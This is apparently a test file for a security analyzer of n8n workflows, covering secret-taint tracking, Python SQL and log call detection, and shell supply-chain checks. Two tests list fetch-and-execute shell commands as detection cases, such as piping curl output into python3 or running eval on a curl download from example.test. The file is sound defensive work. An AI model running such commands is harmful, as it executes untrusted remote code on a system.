import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { fileURLToPath } from "node:url";
import test from "node:test";
import { pythonExecutable } from "../test-support/python-executable.mjs";
import { createContext } from "../dist/workflow/static-context.js";
import { buildValueFlow } from "../dist/workflow/value-flow.js";
import {
  planSubworkflows,
  buildSubworkflowFlows,
} from "../dist/assessment/assessment-subworkflows.js";
import { inspectShellSupplyChain } from "../dist/workflow/shell-supply-chain.js";
import {
  runNativeInspection,
  analyzeNativeInspection,
} from "../dist/runtime/native-inspection.js";
import { analyzeExtendedSinks } from "../dist/rules/extended-sinks.js";

const node = (name, type, parameters = {}, typeVersion = 1) => ({
  id: name,
  name,
  type: `n8n-nodes-base.${type}`,
  parameters,
  typeVersion,
});
const edge = (name) => ({ node: name, type: "main", index: 0 });
const chain = (...nodes) => ({
  nodes,
  connections: Object.fromEntries(
    nodes
      .slice(0, -1)
      .map((n, i) => [n.name, { main: [[edge(nodes[i + 1].name)]] }]),
  ),
});
const key = (ctx, name) => ctx.nodeByName.get(name).key;
const secret = (value) => value.sensitivityClasses.includes("secret_candidate");
const codeFlow = (jsCode) => {
  const ctx = createContext(
    Buffer.from(
      JSON.stringify(
        chain(
          node("Read", "webhook"),
          node("Code", "code", { jsCode }, 2),
          node("Http", "httpRequest", { url: "https://example.test" }, 4.2),
        ),
      ),
    ),
  );
  return { ctx, flow: buildValueFlow(ctx) };
};

test("PR91 unchanged branch values preserve a fixed sibling without exhausting shape limits", () => {
  const fields = Array.from(
    { length: 8 },
    (_, i) => `field${i}:data.field${i}||''`,
  ).join(",");
  const branches = Array.from(
    { length: 8 },
    (_, i) => `const part${i}=data.part${i}||{};`,
  ).join("");
  const { ctx, flow } = codeFlow(
    "const input=$input.first().json;" +
      "const raw=JSON.stringify(input.body||{});const data=input.body||JSON.parse(raw);" +
      `const order={base:'https://example.test',privateValue:$credentials.apiKey,${fields}};` +
      branches +
      "return [{json:order}];",
  );
  assert.equal(
    flow.output(key(ctx, "Code"), "base").constant,
    "https://example.test",
  );
  assert.equal(secret(flow.output(key(ctx, "Code"), "privateValue")), true);
  assert.equal(
    flow.diagnostics.some((d) => d.code === "code_value_shape_limit"),
    false,
  );
});
test("PR91 identical singleton choices do not consume the shape budget twice", () => {
  const declarations = Array.from(
    { length: 60 },
    (_, i) => `const v${i}='literal${i}';`,
  ).join("");
  const { ctx, flow } = codeFlow(
    declarations +
      "if($json.flag){}".repeat(55) +
      "return [{json:{base:'https://example.test'}}];",
  );
  assert.equal(
    flow.output(key(ctx, "Code"), "base").constant,
    "https://example.test",
  );
  assert.equal(
    flow.diagnostics.some((d) => d.code === "code_value_shape_limit"),
    false,
  );
});

const python = (sources) =>
  JSON.parse(
    execFileSync(
      pythonExecutable(),
      [
        fileURLToPath(
          new URL("../tools/native-inspection.py", import.meta.url),
        ),
        "python",
      ],
      {
        input: JSON.stringify({
          fields: sources.map((value, index) => ({
            index,
            value,
            inputProfile: "model_tool",
          })),
        }),
        encoding: "utf8",
        windowsHide: true,
      },
    ),
  );

test("PR91 limits review later iterations observe initially pruned hash updates", () => {
  for (const [list, expected] of [
    ["[]", false],
    ["[1]", false],
    ["[1,2]", true],
    ["$json.items", true],
  ]) {
    const { ctx, flow } = codeFlow(
      `const h=require('crypto').createHash('sha256');let carry='public';for(const x of ${list}){const phase=carry;if(phase!=='public')h.update(carry);carry=$json.secret;}return [{json:{hash:h.digest('hex')}}];`,
    );
    assert.equal(secret(flow.output(key(ctx, "Code"), "hash")), expected, list);
  }
});

test("PR91 limits review break states do not seed another iteration", () => {
  for (const [body, expected] of [
    ["if($json.flag){carry=$json.secret;break;}h.update(carry);", false],
    [
      "if($json.flag){carry=$json.secret;break;}const phase=carry;if(phase!=='public')h.update($json.secret);",
      false,
    ],
    ["if($json.flag){h.update($json.secret);break;}h.update(carry);", true],
  ]) {
    const { ctx, flow } = codeFlow(
      `const h=require('crypto').createHash('sha256');let carry='public';for(const x of [1,2]){${body}}return [{json:{hash:h.digest('hex')}}];`,
    );
    assert.equal(secret(flow.output(key(ctx, "Code"), "hash")), expected, body);
  }
});

test("PR91 limits review expression helpers propagate only actual throws", () => {
  for (const [body, expected] of [
    [
      "function stop(){if(true)throw new Error('stop');}const wrapper=()=>stop();wrapper();",
      true,
    ],
    ["const wrapper=()=>true;wrapper();", false],
    [
      "function stop(){if(true)throw new Error('stop');}const wrapper=()=>stop();try{wrapper();}catch(e){}",
      false,
    ],
  ]) {
    const { ctx, flow } = codeFlow(body + "return [{json:{ok:true}}];");
    assert.equal(
      Boolean(flow.isBlockedByUpstreamGuard(key(ctx, "Http"))),
      expected,
      body,
    );
  }
});

test("PR91 limits review Python empty file arguments do not execute stdin", () => {
  for (const [args, expected] of [
    ["--", true],
    ["-- -", true],
    ["-- ''", false],
    ['-- ""', false],
    ["-u -- ''", false],
  ])
    assert.equal(
      inspectShellSupplyChain(
        `curl https://example.test/x | python3 ${args}`,
      ).risks.some(
        (r) => r.code === "command_remote_script_execution_candidate",
      ),
      expected,
      args,
    );
});

test("PR91 limits review convergence limits retain confirmed mapped field sources", () => {
  const values = Object.fromEntries(
    Array.from({ length: 104 }, (_, i) => ["a" + i, [1, 2, 3, 4]]),
  );
  values.label = "public";
  values.credential = "={{ $credentials.apiKey }}";
  const doc = chain(
    node("Trigger", "executeWorkflowTrigger", { inputSource: "passthrough" }),
    node(
      "Self",
      "executeWorkflow",
      {
        workflowId: "={{ $workflow.id }}",
        workflowInputs: { mappingMode: "defineBelow", value: values },
      },
      1.4,
    ),
  );
  const plan = planSubworkflows(Buffer.from(JSON.stringify(doc))),
    flow = buildSubworkflowFlows(plan.inputs, plan.links, () => []).getFlow(
      plan.inputs[0],
    ),
    ctx = plan.inputs[0].context;
  const label = flow.output(key(ctx, "Trigger"), "label"),
    credential = flow.output(key(ctx, "Trigger"), "credential");
  assert.equal(secret(label), false);
  assert.equal(secret(credential), true);
  assert.ok(
    label.diagnosticCodes.includes("subworkflow_self_reentry_unverified"),
  );
  assert.equal(label.constant, undefined);
});

test("PR91 limits review Python connection and cursor aliases keep DB evidence", () => {
  const result = python([
    "import sqlite3\ncon=sqlite3.connect(':memory:')\nalias=con\nalias.execute(query)",
    "import sqlite3\ncur=sqlite3.connect(':memory:').cursor()\nalias=cur\nalias.execute('SELECT 1')",
    "obj=object()\nalias=obj\nalias.execute(query)",
  ]);
  assert.equal(result.status, "completed");
  for (const index of [0, 1])
    assert.ok(
      result.findings.some(
        (f) => f.fieldIndex === index && f.code === "python_sql_execution_call",
      ),
    );
  assert.ok(
    result.findings.some(
      (f) => f.fieldIndex === 0 && f.code === "python_external_input_sql_call",
    ),
  );
  assert.equal(
    result.findings.some((f) => f.fieldIndex === 2 && f.code.includes("sql")),
    false,
  );
});

test("PR91 limits review informational SQL cannot crowd out later log findings", () => {
  const source =
    "import sqlite3\ncur=sqlite3.connect(':memory:').cursor()\n" +
    "cur.execute('SELECT 1')\n".repeat(256) +
    "print(query)\n";
  const result = python([source]);
  assert.equal(result.status, "completed");
  for (const code of [
    "python_sql_execution_call",
    "python_log_call",
    "python_external_input_log_call",
  ])
    assert.ok(
      result.findings.some((f) => f.code === code),
      code,
    );
  assert.equal(
    result.findings.filter((f) => f.code === "python_sql_execution_call")
      .length,
    1,
  );
});

test("PR91 limits review newly discovered loop writes participate in convergence", () => {
  for (const [list, hashSecret, valueSecret] of [
    ["[1]", false, false],
    ["[1,2]", false, true],
    ["[1,2,3]", true, true],
  ]) {
    const { ctx, flow } = codeFlow(
      `const h=require('crypto').createHash('sha256');let gate='first',v='public';for(const x of ${list}){const p=gate;if(p==='later'){h.update(v);v=$json.secret;}gate='later';}return [{json:{hash:h.digest('hex'),value:v}}];`,
    );
    assert.equal(
      secret(flow.output(key(ctx, "Code"), "hash")),
      hashSecret,
      list,
    );
    assert.equal(
      secret(flow.output(key(ctx, "Code"), "value")),
      valueSecret,
      list,
    );
  }
});

test("PR91 limits review recursive fallback propagates dependency sources and preserves public fields", () => {
  const value = {
    a: "={{ $json.b }}",
    b: "={{ $json.c }}",
    c: "={{ $json.d }}",
    d: "={{ $json.e }}",
    e: "={{ $credentials.apiKey }}",
    label: "public",
    identity: "={{ $json.label }}",
    quoted: "={{ '$json.e' }}",
  };
  const doc = chain(
    node("Trigger", "executeWorkflowTrigger", { inputSource: "passthrough" }),
    node(
      "Http",
      "httpRequest",
      {
        url: "https://example.test",
        sendBody: true,
        specifyBody: "json",
        jsonBody: "={{ $json.a }}",
      },
      4.2,
    ),
  );
  doc.nodes.push(
    node(
      "Self",
      "executeWorkflow",
      {
        workflowId: "={{ $workflow.id }}",
        workflowInputs: { mappingMode: "defineBelow", value },
        options: { waitForSubWorkflow: false },
      },
      1.4,
    ),
  );
  doc.connections.Trigger.main[0].push(edge("Self"));
  const planned = planSubworkflows(Buffer.from(JSON.stringify(doc))),
    flow = buildSubworkflowFlows(
      planned.inputs,
      planned.links,
      () => [],
    ).getFlow(planned.inputs[0]),
    ctx = planned.inputs[0].context;
  assert.equal(secret(flow.output(key(ctx, "Trigger"), "a")), true);
  for (const field of ["label", "identity", "quoted"])
    assert.equal(secret(flow.output(key(ctx, "Trigger"), field)), false, field);
  assert.ok(
    analyzeExtendedSinks(ctx, flow)
      .flatMap((r) => r.findings)
      .some((f) =>
        f.evidence.some((e) => e.code === "secret_candidate_transferred"),
      ),
  );
});

test("PR91 limits review known DB names propagate through with bindings", () => {
  const result = python([
    "import sqlite3\ncon=sqlite3.connect(':memory:')\nwith con as alias:\n alias.execute(query)",
    "import psycopg2\ncur=psycopg2.connect('synthetic').cursor()\nwith cur as alias:\n alias.execute(query)",
    "obj=object()\nwith obj as alias:\n alias.execute(query)",
  ]);
  for (const index of [0, 1])
    assert.ok(
      result.findings.some(
        (f) =>
          f.fieldIndex === index && f.code === "python_external_input_sql_call",
      ),
    );
  assert.equal(
    result.findings.some((f) => f.fieldIndex === 2 && f.code.includes("sql")),
    false,
  );
});

test("PR91 limits review repeated same-code SQL candidates reserve other risk codes", () => {
  const result = python([
    "import sqlite3\ncur=sqlite3.connect(':memory:').cursor()\n" +
      "cur.execute(query)\n".repeat(255) +
      "print(query)\n",
  ]);
  for (const code of [
    "python_sql_execution_call",
    "python_external_input_sql_call",
    "python_log_call",
    "python_external_input_log_call",
  ])
    assert.ok(
      result.findings.some((f) => f.code === code),
      code,
    );
  assert.equal(
    result.findings.filter((f) => f.code === "python_external_input_sql_call")
      .length,
    1,
  );
});

test("PR91 limits review native assessment retains risk candidates before informational observations", async () => {
  const low =
      "import sqlite3\ncon=sqlite3.connect(':memory:')\ncon.execute('SELECT 1')\nopen('report.txt')",
    high =
      "import sqlite3\ncon=sqlite3.connect(':memory:')\ncon.execute(_json['query'])";
  const doc = chain(
    node("Start", "manualTrigger"),
    ...Array.from({ length: 65 }, (_, i) =>
      node(
        "P" + i,
        "code",
        { language: "pythonNative", pythonCode: i === 64 ? high : low },
        2,
      ),
    ),
  );
  const ctx = createContext(Buffer.from(JSON.stringify(doc))),
    raw = await runNativeInspection(ctx, {
      modes: ["python"],
      pythonExecutable: pythonExecutable(),
    });
  assert.equal(raw.modes[0].status, "completed");
  assert.ok(
    raw.modes[0].findings.some(
      (f) => f.code === "python_external_input_sql_call",
    ),
  );
  const rule = analyzeNativeInspection(ctx, raw).find((r) =>
    r.findings.some(
      (f) =>
        f.location.nodeKey === key(ctx, "P64") &&
        f.evidence.some((e) => e.code === "python_external_input_sql_call"),
    ),
  );
  assert.ok(rule);
  assert.ok(rule.findings.length <= 128);
  assert.ok(rule.findings.some((f) => f.severity === "info"));
});

test("PR91 limits review download substitutions must reach executable input", () => {
  for (const [command, expected] of [
    ["sh -c 'echo ok' \"$(curl https://example.test/data)\"", false],
    ['sh -c \'echo "$1"\' _ "$(curl https://example.test/data)"', false],
    ['sh -c \'eval "$1"\' _ "$(curl https://example.test/data)"', true],
    ['sh -c "$(curl https://example.test/data)"', true],
    ['bash "$(curl https://example.test/data)"', true],
    ['bash -s -- "$(curl https://example.test/data)"', false],
    ["python3 -c 'print(1)' \"$(curl https://example.test/data)\"", false],
    ['python3 -c "$(curl https://example.test/data)"', true],
    ['node local.js "$(curl https://example.test/data)"', false],
    ['eval "$(curl https://example.test/data)"', true],
  ])
    assert.equal(
      inspectShellSupplyChain(command).risks.some(
        (r) => r.code === "command_remote_script_execution_candidate",
      ),
      expected,
      command,
    );
});
